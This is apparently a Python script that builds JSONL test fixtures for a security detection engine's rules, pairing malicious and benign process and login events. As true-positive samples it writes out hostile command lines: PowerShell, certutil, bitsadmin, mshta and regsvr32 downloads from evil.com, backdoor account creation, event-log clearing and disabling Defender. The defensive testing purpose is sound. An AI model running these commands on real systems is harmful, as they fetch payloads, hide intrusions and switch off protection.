#!/usr/bin/env python3
"""Generate rule fixture JSONL files for all registered detection rules.

Each rule gets >=3 true-positive cases, >=3 benign near-misses, >=1 edge case.
Output: tests/fixtures/rules/<rule_id>.jsonl
"""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

FIXTURE_DIR = Path(__file__).resolve().parents[1] / "tests" / "fixtures" / "rules"
FIXTURE_DIR.mkdir(parents=True, exist_ok=True)

UTC = timezone.utc


def make_event(
    event_id: str,
    rule_id: str,
    expected_alert: bool,
    process_name: str | None = None,
    command_line: str | None = None,
    ppid: int | None = None,
    pid: int | None = None,
    host: str = "host-1",
    user: str = "user-1",
    timestamp: str | None = None,
    source_address: str | None = None,
    outcome: str | None = None,
    event_type: str = "process.create",
    remote_address: str | None = None,
    remote_port: int | None = None,
    parent_name: str | None = None,
    parent_pid: int | None = None,
) -> dict:
    if timestamp is None:
        timestamp = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")

    raw: dict = {
        "event_id": event_id,
        "timestamp": timestamp,
        "event_type": event_type,
        "user": user,
        "host": host,
        "process": {},
    }
    if process_name is not None:
        raw["process"]["name"] = process_name
        raw["process"]["pid"] = pid or 1000
        raw["process"]["ppid"] = ppid
        raw["process"]["command_line"] = command_line
        raw["process"]["user"] = user
    if parent_name is not None:
        raw["parent_process"] = {
            "name": parent_name,
            "pid": parent_pid or 999,
        }
    if source_address is not None:
        raw["source_address"] = source_address
    if remote_address is not None:
        raw["network"] = {
            "direction": "outbound",
            "remote_address": remote_address,
            "remote_port": remote_port or 443,
            "protocol": "tcp",
        }
    if outcome is not None:
        raw["authentication"] = {
            "outcome": outcome,
            "username": user,
            "source_address": source_address,
        }

    return {
        "event_id": event_id,
        "rule_id": rule_id,
        "expected_alert": expected_alert,
        "event": raw,
    }


def write_fixture(rule_id: str, events: list[dict]) -> None:
    path = FIXTURE_DIR / f"{rule_id}.jsonl"
    with open(path, "w") as fh:
        for ev in events:
            ev["rule_id"] = rule_id
            fh.write(json.dumps(ev) + "\n")
    tp = sum(1 for e in events if e.get("expected_alert"))
    benign = sum(1 for e in events if not e.get("expected_alert"))
    print(f"  {path.name}: {len(events)} events (TP={tp}, benign={benign})")


base = datetime(2024, 1, 15, 10, 0, 0, tzinfo=UTC)

# ── FailedLoginBurstRule ──────────────────────────────────────────────────
events = []
for i in range(6):
    events.append(
        make_event(
            f"evt-failed-login-tp-{i}",
            "sentinelforge.detection.failed_login_burst",
            True,
            process_name="sshd",
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 30)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            source_address="203.0.113.45",
            outcome="failure",
            event_type="auth.login.failure",
        )
    )
for i in range(3):
    events.append(
        make_event(
            f"evt-failed-login-benign-{i}",
            "sentinelforge.detection.failed_login_burst",
            False,
            process_name="sshd",
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 300)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            source_address="10.0.1.50",
            outcome="failure",
            event_type="auth.login.failure",
        )
    )
events.append(
    make_event(
        "evt-failed-login-edge-1",
        "sentinelforge.detection.failed_login_burst",
        False,
        process_name="sshd",
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.failed_login_burst", events)

# ── PasswordSprayRule ─────────────────────────────────────────────────────
events = []
for i in range(8):
    events.append(
        make_event(
            f"evt-password-spray-tp-{i}",
            "sentinelforge.detection.password_spray",
            True,
            process_name="sshd",
            host="host-1",
            user=f"user{i:03d}",
            timestamp=(base + timedelta(seconds=i * 10)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            source_address="203.0.113.99",
            outcome="failure",
            event_type="auth.login.failure",
        )
    )
for i in range(3):
    events.append(
        make_event(
            f"evt-password-spray-benign-{i}",
            "sentinelforge.detection.password_spray",
            False,
            process_name="sshd",
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            source_address="10.0.1.50",
            outcome="success",
            event_type="auth.login.failure",
        )
    )
events.append(
    make_event(
        "evt-password-spray-edge-1",
        "sentinelforge.detection.password_spray",
        False,
        process_name="sshd",
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.password_spray", events)

# ── SuspiciousPowerShellRule ──────────────────────────────────────────────
events = []
ps_cmds = [
    "powershell.exe -EncodedCommand U2V0LUV4ZWN1dGlvblBvbGljeSBFeGVjdXRpb24=",
    "powershell.exe -Hidden -ExecutionPolicy Bypass",
    'powershell.exe -Command "Invoke-WebRequest http://evil.com/s.bin -OutFile s.bin; Start-Process s.bin"',
]
for i, cmd in enumerate(ps_cmds):
    events.append(
        make_event(
            f"evt-powershell-tp-{i}",
            "sentinelforge.detection.suspicious_powershell",
            True,
            process_name="powershell.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        "powershell.exe -Command Get-Process",
        "powershell.exe -Command Get-Service",
        "powershell.exe -Command Get-Content C:\\\\temp\\\\log.txt",
    ]
):
    events.append(
        make_event(
            f"evt-powershell-benign-{i}",
            "sentinelforge.detection.suspicious_powershell",
            False,
            process_name="powershell.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-powershell-edge-1",
        "sentinelforge.detection.suspicious_powershell",
        False,
        process_name="powershell.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.suspicious_powershell", events)

# ── SuspiciousProcessTreeRule (needs parent-child) ────────────────────────
events = []
for i, (parent, child_cmd) in enumerate(
    [
        (
            "WINWORD.EXE",
            "powershell.exe -Command IEX(New-Object Net.WebClient).DownloadString('http://evil.com/p.ps1')",
        ),
        ("EXCEL.EXE", "cmd.exe /c powershell.exe -enc SQBFAFgA"),
        ("OUTLOOK.EXE", "mshta.exe http://evil.com/payload.hta"),
    ]
):
    events.append(
        make_event(
            f"evt-processtree-tp-{i}-parent",
            "sentinelforge.detection.suspicious_processtree",
            False,
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 120)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            pid=1000 + i,
        )
    )
    events.append(
        make_event(
            f"evt-processtree-tp-{i}-child",
            "sentinelforge.detection.suspicious_processtree",
            True,
            process_name=child_cmd.split()[0],
            command_line=child_cmd,
            ppid=1000 + i,
            pid=2000 + i,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 120 + 1)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )

for i, (parent, child) in enumerate(
    [
        ("explorer.exe", "notepad.exe"),
        ("chrome.exe", "conhost.exe"),
        ("svchost.exe", "dwm.exe"),
    ]
):
    events.append(
        make_event(
            f"evt-processtree-benign-{i}-parent",
            "sentinelforge.detection.suspicious_processtree",
            False,
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 120)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            pid=3000 + i,
        )
    )
    events.append(
        make_event(
            f"evt-processtree-benign-{i}-child",
            "sentinelforge.detection.suspicious_processtree",
            False,
            process_name=child,
            command_line=child,
            ppid=3000 + i,
            pid=4000 + i,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 120 + 1)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )

events.append(
    make_event(
        "evt-processtree-edge-1",
        "sentinelforge.detection.suspicious_processtree",
        False,
        process_name="powershell.exe",
        command_line="powershell.exe -Command Get-Date",
        ppid=None,
        pid=9999,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.suspicious_processtree", events)

# ── WindowsCommandShellRule (needs parent-child) ──────────────────────────
events = []
for i, (parent, cmd) in enumerate(
    [
        ("WINWORD.EXE", "cmd.exe /c powershell.exe -enc SQBFAFgA"),
        ("EXCEL.EXE", "cmd.exe /c certutil -urlcache -f http://evil.com/p.exe p.exe"),
        ("OUTLOOK.EXE", "cmd.exe /c bitsadmin /transfer http://evil.com/p.exe p.exe"),
    ]
):
    events.append(
        make_event(
            f"evt-windows_command_shell-tp-{i}-parent",
            "sentinelforge.detection.windows_command_shell",
            False,
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 120)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            pid=5000 + i,
        )
    )
    events.append(
        make_event(
            f"evt-windows_command_shell-tp-{i}-child",
            "sentinelforge.detection.windows_command_shell",
            True,
            process_name="cmd.exe",
            command_line=cmd,
            ppid=5000 + i,
            pid=6000 + i,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 120 + 1)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )

for i, (parent, cmd) in enumerate(
    [
        ("explorer.exe", "cmd.exe /c dir"),
        ("svchost.exe", "cmd.exe /c ipconfig"),
        ("services.exe", "cmd.exe /c echo hello"),
    ]
):
    events.append(
        make_event(
            f"evt-windows_command_shell-benign-{i}-parent",
            "sentinelforge.detection.windows_command_shell",
            False,
            process_name=parent,
            command_line=None,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 120)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            pid=7000 + i,
        )
    )
    events.append(
        make_event(
            f"evt-windows_command_shell-benign-{i}-child",
            "sentinelforge.detection.windows_command_shell",
            False,
            process_name="cmd.exe",
            command_line=cmd,
            ppid=7000 + i,
            pid=8000 + i,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 120 + 1)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )

events.append(
    make_event(
        "evt-windows_command_shell-edge-1",
        "sentinelforge.detection.windows_command_shell",
        False,
        process_name="cmd.exe",
        command_line=None,
        ppid=None,
        pid=9999,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.windows_command_shell", events)

# ── C2BeaconRule (needs NetworkInfo) ──────────────────────────────────────
events = []
for i in range(6):
    events.append(
        make_event(
            f"evt-c2_beacon-tp-{i}",
            "sentinelforge.detection.c2_beacon",
            True,
            process_name="svchost.exe",
            command_line=None,
            host="host-1",
            user="SYSTEM",
            timestamp=(base + timedelta(seconds=i * 300)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            remote_address="203.0.113.88",
            remote_port=443,
            event_type="network.connection",
        )
    )
for i in range(3):
    events.append(
        make_event(
            f"evt-c2_beacon-benign-{i}",
            "sentinelforge.detection.c2_beacon",
            False,
            process_name="svchost.exe",
            command_line=None,
            host="host-1",
            user="SYSTEM",
            timestamp=(base + timedelta(seconds=i * 300)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
            remote_address="10.0.1.50",
            remote_port=443,
            event_type="network.connection",
        )
    )
events.append(
    make_event(
        "evt-c2_beacon-edge-1",
        "sentinelforge.detection.c2_beacon",
        False,
        process_name="svchost.exe",
        command_line=None,
        host="host-1",
        user="SYSTEM",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
        event_type="network.connection",
    )
)
write_fixture("sentinelforge.detection.c2_beacon", events)

# ── ScheduledTaskRule ─────────────────────────────────────────────────────
events = []
schtasks_cmds = [
    'schtasks.exe /create /tn "SystemUpdate" /tr "C:\\\\temp\\\\payload.exe" /sc daily /st 09:00',
    "schtasks /create /tn UpdateTask /tr powershell.exe -enc SQBFAFgA /sc onstart /ru SYSTEM",
    'schtasks.exe /create /tn "AdobeFlashUpdate" /tr "C:\\\\Windows\\\\Temp\\\\update.exe" /sc minute /mo 30',
]
for i, cmd in enumerate(schtasks_cmds):
    events.append(
        make_event(
            f"evt-scheduled_task-tp-{i}",
            "sentinelforge.detection.scheduled_task",
            True,
            process_name="schtasks.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        'schtasks /query /tn "SystemUpdate"',
        'schtasks /end /tn "AdobeUpdate"',
        'schtasks /run /tn "GoogleUpdate"',
    ]
):
    events.append(
        make_event(
            f"evt-scheduled_task-benign-{i}",
            "sentinelforge.detection.scheduled_task",
            False,
            process_name="schtasks.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-scheduled_task-edge-1",
        "sentinelforge.detection.scheduled_task",
        False,
        process_name="schtasks.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.scheduled_task", events)

# ── LocalAccountCreationRule ──────────────────────────────────────────────
events = []
net_user_cmds = [
    "net user attacker Password123 /add",
    "net1 user backdoor P@ssw0rd /add /comment:admin",
    "net user eviladmin Str0ngPass! /add /expires:never /active:yes",
]
for i, cmd in enumerate(net_user_cmds):
    events.append(
        make_event(
            f"evt-local_account_creation-tp-{i}",
            "sentinelforge.detection.local_account_creation",
            True,
            process_name="net.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        "net user jdoe",
        "net user olduser /delete",
        "net user /domain",
    ]
):
    events.append(
        make_event(
            f"evt-local_account_creation-benign-{i}",
            "sentinelforge.detection.local_account_creation",
            False,
            process_name="net.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-local_account_creation-edge-1",
        "sentinelforge.detection.local_account_creation",
        False,
        process_name="net.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.local_account_creation", events)

# ── EventLogClearingRule ──────────────────────────────────────────────────
events = []
wevtutil_cmds = [
    "wevtutil cl Security",
    "wevtutil cl System",
    "wevtutil cl Application",
]
for i, cmd in enumerate(wevtutil_cmds):
    events.append(
        make_event(
            f"evt-event_log_clearing-tp-{i}",
            "sentinelforge.detection.event_log_clearing",
            True,
            process_name="wevtutil.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        "wevtutil el",
        "wevtutil qe Security /c:10 /f:text",
        "wevtutil gl Security",
    ]
):
    events.append(
        make_event(
            f"evt-event_log_clearing-benign-{i}",
            "sentinelforge.detection.event_log_clearing",
            False,
            process_name="wevtutil.exe",
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-event_log_clearing-edge-1",
        "sentinelforge.detection.event_log_clearing",
        False,
        process_name="wevtutil.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.event_log_clearing", events)

# ── DisableDefenderRule ───────────────────────────────────────────────────
events = []
defender_cmds = [
    'powershell.exe -ExecutionPolicy Bypass -Command "Set-MpPreference -DisableRealtimeMonitoring $true"',
    "sc stop WinDefend",
    "net stop WinDefend",
]
for i, cmd in enumerate(defender_cmds):
    events.append(
        make_event(
            f"evt-disable_defender-tp-{i}",
            "sentinelforge.detection.disable_defender",
            True,
            process_name=cmd.split()[0],
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        "powershell.exe -Command Get-MpPreference",
        "sc query WinDefend",
        "net start WinDefend",
    ]
):
    events.append(
        make_event(
            f"evt-disable_defender-benign-{i}",
            "sentinelforge.detection.disable_defender",
            False,
            process_name=cmd.split()[0],
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-disable_defender-edge-1",
        "sentinelforge.detection.disable_defender",
        False,
        process_name="powershell.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.disable_defender", events)

# ── LolbinProxyExecutionRule ──────────────────────────────────────────────
events = []
lolbin_cmds = [
    "mshta.exe http://evil.com/payload.hta",
    "rundll32.exe C:\\\\temp\\\\payload.dll,EntryPoint",
    "regsvr32.exe /s /n /u /i:http://evil.com/sct.sct scrobj.dll",
]
for i, cmd in enumerate(lolbin_cmds):
    events.append(
        make_event(
            f"evt-lolbin_proxy_execution-tp-{i}",
            "sentinelforge.detection.lolbin_proxy_execution",
            True,
            process_name=cmd.split()[0],
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=i * 60)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        )
    )
for i, cmd in enumerate(
    [
        "mshta.exe C:\\\\Windows\\\\System32\\\\mshta.exe",
        "rundll32.exe shell32.dll,Control_RunDLL",
        "regsvr32.exe /s oleaut32.dll",
    ]
):
    events.append(
        make_event(
            f"evt-lolbin_proxy_execution-benign-{i}",
            "sentinelforge.detection.lolbin_proxy_execution",
            False,
            process_name=cmd.split()[0],
            command_line=cmd,
            host="host-1",
            user="admin",
            timestamp=(base + timedelta(seconds=(i + 10) * 60)).strftime(
                "%Y-%m-%dT%H:%M:%SZ"
            ),
        )
    )
events.append(
    make_event(
        "evt-lolbin_proxy_execution-edge-1",
        "sentinelforge.detection.lolbin_proxy_execution",
        False,
        process_name="mshta.exe",
        command_line=None,
        host="host-1",
        user="admin",
        timestamp=base.strftime("%Y-%m-%dT%H:%M:%SZ"),
    )
)
write_fixture("sentinelforge.detection.lolbin_proxy_execution", events)

print(f"\nAll fixture files written to {FIXTURE_DIR}")
for f in sorted(FIXTURE_DIR.glob("*.jsonl")):
    print(f"  {f.name}")
